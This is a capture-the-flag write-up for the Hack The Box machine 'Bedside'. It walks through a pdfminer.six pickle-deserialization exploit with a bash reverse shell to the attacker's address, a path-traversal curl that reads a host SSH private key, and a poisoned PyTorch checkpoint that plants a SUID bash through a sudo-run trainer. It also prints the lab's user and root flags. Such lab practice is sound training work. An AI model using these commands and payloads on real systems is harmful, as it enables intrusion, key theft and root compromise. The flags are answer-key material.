# HTB Bedside — 10.129.189.219

The path was PDF processing RCE as datawrangler in a container, a host file read to obtain developer’s SSH key, then unsafe checkpoint loading through a sudo-run training script.

Use your own HTB VPN address in place of 10.10.17.145.

## 1. Find the research portal

A port scan showed SSH and HTTP:

nmap -p- -T4 --min-rate 1000 --open 10.129.189.219
nmap -sC -sV -p 22,80 10.129.189.219

The main site redirected to bedside.htb. Virtual-host discovery revealed research.bedside.htb; add both names locally:

10.129.189.219 bedside.htb research.bedside.htb

The research site accepts PDFs and processes them with pdfminer.six. I used the CVE-2025-64512 PoC, which exploits unsafe pickle deserialization during PDF CMap processing.Exploit Intel’s Bedside analysis (https://exploit-intel.com/exploit/3684219551712854)

Start a listener:

nc -lvnp 4446

Then run the PoC, adjusting the callback address:

git clone https://github.com/jinook-kim/cve-2025-64512_poc /tmp/cve64512

python3 /tmp/cve64512/cve_2025_64512.py \
  --url http://research.bedside.htb/ \
  --path /var/www/research.bedside.htb/uploads \
  --name shell \
  --command "bash -c 'bash -i >& /dev/tcp/10.10.17.145/4446 0>&1'" \
  --wait 35

The callback provided a shell as datawrangler inside the data-wrangler container.

## 2. Read the developer SSH key

The container could reach the host’s internal service at 172.17.0.1:3000. A traversal request read files from the host filesystem. Preserve the ../ components in the URL:

curl --path-as-is \
  'http://172.17.0.1:3000/../../../../home/developer/.ssh/id_rsa'

Save the returned key on your attack machine, then connect as developer:

chmod 600 developer_id_rsa
ssh -i developer_id_rsa developer@10.129.189.219

The user flag was in /home/developer/user.txt:

cat /home/developer/user.txt

94681d52cf16dfa1be17b0f58062aa6e

## 3. Poison the training checkpoint

Check the sudo permissions:

sudo -l

developer can run this command without a password:

/usr/bin/python3 /opt/trainer/bedside_trainer.py

The trainer loads the newest .pt file from /datastore/checkpoints. That directory is writable by datawrangler through the shared datastore, and the trainer deserializes the checkpoint as root.

Create a malicious checkpoint on your attack machine with PyTorch:

import os
import torch

class Payload:
    def __reduce__(self):
        return (
            os.system,
            ("cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash",),
        )

torch.save(
    {"model": Payload(), "optimizer": {}, "epoch": 1},
    "/tmp/root.pt",
)

Serve it from your attack machine:

python3 -m http.server 8888 --directory /tmp

From the datawrangler shell, download it into the checkpoint directory:

python3 - <<'PY'
import urllib.request

data = urllib.request.urlopen("http://10.10.17.145:8888/root.pt").read()
open("/datastore/checkpoints/root.pt", "wb").write(data)
PY

The trainer also needs a valid image in /datastore/processed to build its model. I staged a minimal PNG from the container and ran the trainer once; it promoted the image from staging. Existing .txt outputs in processed caused the first run to fail while loading a text file, so I removed those generated .txt files, leaving the PNG in place.

## 4. Run the trainer and get root

Run the exact sudo command shown by sudo -l, without extra arguments:

sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py

The malicious object runs during checkpoint loading. The trainer then raises an error because the payload’s return value is not a model state dictionary; the SUID Bash binary has already been created. Use it to read the root flag:

/var/tmp/rootbash -p -c 'id; cat /root/root.txt'

08489476da6142f21ee059b93a500970
